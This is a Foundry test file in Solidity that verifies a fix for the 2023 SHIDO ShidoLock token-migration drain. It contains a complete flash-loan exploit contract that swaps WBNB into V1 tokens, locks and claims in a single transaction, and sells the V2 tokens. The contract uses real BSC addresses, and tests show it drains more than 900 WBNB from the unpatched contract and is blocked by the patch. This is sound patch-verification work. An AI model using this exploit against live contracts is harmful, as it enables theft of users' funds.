// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";
import "./../interface.sol";

// Patch verification for the SHIDO (June 2023) ShidoLock migration drain.
//
// The fix (patch/fix.diff): lockTokens() records a per-user unlock time
// (block.timestamp + 1 days) and claimTokens() reverts with WaitNotOver() until both the
// global lockTimestamp and the caller's own unlock time have passed. The patched runtime in
// patch/runtime/<address>.hex is the patched source (patch/src/ShidoLock.sol) compiled with
// the on-chain contract's exact compiler settings; it is built by crypto-training's
// scripts/build-poc-patch.mjs and is the same code the EVM Playground runs in "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2023-06-SHIDO_exp --match-path test/SHIDO_patch.sol -vv

interface IShidoLockP {
    function lockTokens() external;
    function claimTokens() external;
    function lockTimestamp() external view returns (uint256);
    function userShidoV1(address) external view returns (uint256);
    function userShidoV2(address) external view returns (uint256);
}

interface IFeeFreeRouterP {
    function addLiquidityETH(
        address token,
        uint256 amountTokenDesired,
        uint256 amountTokenMin,
        uint256 amountETHMin,
        address payable to,
        uint256 deadline
    ) external payable returns (uint256 amountToken, uint256 amountETH, uint256 liquidity);
}

IERC20 constant V2_TOKEN = IERC20(0xa963eE460Cf4b474c35ded8fFF91c4eC011FB640);
IERC20 constant V1_TOKEN = IERC20(0x733Af324146DCfe743515D8D77DC25140a07F9e0);
IERC20 constant WBNB_TOKEN = IERC20(0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c);
Uni_Router_V2 constant ROUTER = Uni_Router_V2(0x10ED43C718714eb63d5aA57B78B54704E256024E);
IFeeFreeRouterP constant FEE_FREE_ROUTER = IFeeFreeRouterP(0x9869674E80D632F93c338bd398408273D20a6C8e);
IShidoLockP constant SHIDO_LOCK = IShidoLockP(0xaF0CA21363219C8f3D8050E7B61Bb5f04e02F8D4);
address constant DODO = 0x81917eb96b397dFb1C6000d28A5bc08c0f05fC1d;
address constant REWARD_WALLET = 0x7ef6E527969054afbc0980E00C51D2E645b4A5ef;
address constant SHIDO_WBNB_PAIR = 0x0fb0dA54b6eF183fB4b67BFe01af44e06D576Ef3;

/// The DeFiHackLabs attack from test/SHIDO_exp.sol, moved into its own contract so it can
/// run against both versions (same calls, same amounts).
contract SHIDOAttacker {
    function run() external {
        DVM(DODO).flashLoan(40 * 1e18, 0, address(this), new bytes(1));
    }

    function DPPFlashLoanCall(address, uint256 baseAmount, uint256, bytes calldata) external {
        WBNBToSHIDOINU();
        LockAndClaimToken();
        SHIDOToWBNB();

        WBNB_TOKEN.transfer(DODO, baseAmount);
    }

    function WBNBToSHIDOINU() internal {
        WBNB_TOKEN.approve(address(ROUTER), 100_000 * 1e18);
        address[] memory path = new address[](2);
        path[0] = address(WBNB_TOKEN);
        path[1] = address(V1_TOKEN);
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(
            39 * 1e18, 0, path, address(FEE_FREE_ROUTER), block.timestamp
        );
        WBNB_TOKEN.withdraw(10 * 1e15);
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(10 * 1e15, 0, path, address(this), block.timestamp);
        V1_TOKEN.approve(address(FEE_FREE_ROUTER), 1e27);
        FEE_FREE_ROUTER.addLiquidityETH{value: 0.01 ether}(
            address(V1_TOKEN), 1e9, 1, 1, payable(address(this)), block.timestamp
        );
    }

    function LockAndClaimToken() internal {
        V1_TOKEN.approve(address(SHIDO_LOCK), type(uint256).max);
        SHIDO_LOCK.lockTokens();
        SHIDO_LOCK.claimTokens();
    }

    function SHIDOToWBNB() internal {
        V2_TOKEN.approve(address(ROUTER), type(uint256).max);
        address[] memory path = new address[](2);
        path[0] = address(V2_TOKEN);
        path[1] = address(WBNB_TOKEN);
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(
            V2_TOKEN.balanceOf(address(this)), 0, path, address(this), block.timestamp
        );
    }

    receive() external payable {}
}

contract SHIDOPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0xaf0ca21363219c8f3d8050e7b61bb5f04e02f8d4.hex";
    bytes4 constant WAIT_NOT_OVER = bytes4(keccak256("WaitNotOver()"));

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 29_365_171);
        vm.label(address(V1_TOKEN), "SHIDOINU");
        vm.label(address(V2_TOKEN), "SHIDO");
        vm.label(address(WBNB_TOKEN), "WBNB");
        vm.label(address(SHIDO_LOCK), "ShidoLock");
        vm.label(address(FEE_FREE_ROUTER), "FeeFreeRouter");
        vm.label(address(ROUTER), "Router");
        vm.label(DODO, "dodo");
    }

    function _applyPatch() internal {
        vm.etch(address(SHIDO_LOCK), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// Control: the original ShidoLock pays out the bought V1 as V2 and the pool is drained.
    function test_vulnerable_exploitDrainsPool() public {
        uint256 poolBefore = WBNB_TOKEN.balanceOf(SHIDO_WBNB_PAIR);
        SHIDOAttacker attacker = new SHIDOAttacker();
        attacker.run();
        uint256 profit = WBNB_TOKEN.balanceOf(address(attacker));
        emit log_named_decimal_uint("vulnerable: attacker WBNB profit", profit, 18);
        emit log_named_decimal_uint("vulnerable: pool WBNB before", poolBefore, 18);
        emit log_named_decimal_uint("vulnerable: pool WBNB after", WBNB_TOKEN.balanceOf(SHIDO_WBNB_PAIR), 18);
        assertGt(profit, 900 ether, "vulnerable ShidoLock should let the attacker net > 900 WBNB");
    }

    /// The patched ShidoLock: the same attack reverts in claimTokens() and nothing moves.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 poolBefore = WBNB_TOKEN.balanceOf(SHIDO_WBNB_PAIR);
        uint256 rewardV2Before = V2_TOKEN.balanceOf(REWARD_WALLET);
        SHIDOAttacker attacker = new SHIDOAttacker();

        vm.expectRevert(WAIT_NOT_OVER);
        attacker.run();

        emit log_named_decimal_uint("patched: attacker WBNB", WBNB_TOKEN.balanceOf(address(attacker)), 18);
        emit log_named_decimal_uint("patched: pool WBNB after", WBNB_TOKEN.balanceOf(SHIDO_WBNB_PAIR), 18);
        emit log_named_decimal_uint("patched: reward wallet SHIDO after", V2_TOKEN.balanceOf(REWARD_WALLET), 18);
        assertEq(WBNB_TOKEN.balanceOf(address(attacker)), 0, "attacker gains nothing");
        assertEq(WBNB_TOKEN.balanceOf(SHIDO_WBNB_PAIR), poolBefore, "SHIDO-V2/WBNB pool keeps its WBNB");
        assertEq(V2_TOKEN.balanceOf(REWARD_WALLET), rewardV2Before, "reward wallet keeps its V2");
    }

    /// The patch keeps the migration working: a V1 holder who locks can claim V2 1:1 (in whole
    /// tokens) once its one-day lock period has passed, and not before.
    function test_patched_migrationClaimableAfterLockPeriod() public {
        _applyPatch();
        address holder = makeAddr("holder");
        deal(address(WBNB_TOKEN), holder, 1 ether);

        vm.startPrank(holder);
        WBNB_TOKEN.approve(address(ROUTER), 1 ether);
        address[] memory path = new address[](2);
        path[0] = address(WBNB_TOKEN);
        path[1] = address(V1_TOKEN);
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(1 ether, 0, path, holder, block.timestamp);
        uint256 v1 = V1_TOKEN.balanceOf(holder);
        assertGt(v1, 0, "holder owns V1");

        V1_TOKEN.approve(address(SHIDO_LOCK), type(uint256).max);
        SHIDO_LOCK.lockTokens();
        assertEq(SHIDO_LOCK.userShidoV1(holder), v1, "whole V1 balance credited");
        assertEq(V1_TOKEN.balanceOf(holder), 0, "V1 moved to the reward wallet");

        // Same block, and still one second short of the lock period: no claim yet.
        vm.expectRevert(WAIT_NOT_OVER);
        SHIDO_LOCK.claimTokens();
        vm.warp(block.timestamp + 1 days - 1);
        vm.expectRevert(WAIT_NOT_OVER);
        SHIDO_LOCK.claimTokens();

        vm.warp(block.timestamp + 1);
        uint256 v2Before = V2_TOKEN.balanceOf(holder);
        SHIDO_LOCK.claimTokens();
        vm.stopPrank();

        uint256 received = V2_TOKEN.balanceOf(holder) - v2Before;
        emit log_named_decimal_uint("patched: V1 locked (9 dec)", v1, 9);
        emit log_named_decimal_uint("patched: V2 received (18 dec)", received, 18);
        assertEq(SHIDO_LOCK.userShidoV1(holder), 0, "credit consumed");
        assertEq(SHIDO_LOCK.userShidoV2(holder), v1 * 1e9, "V2 credited 1:1 in whole tokens");
        assertEq(received, v1 * 1e9, "holder receives the full V2 amount");
    }
}
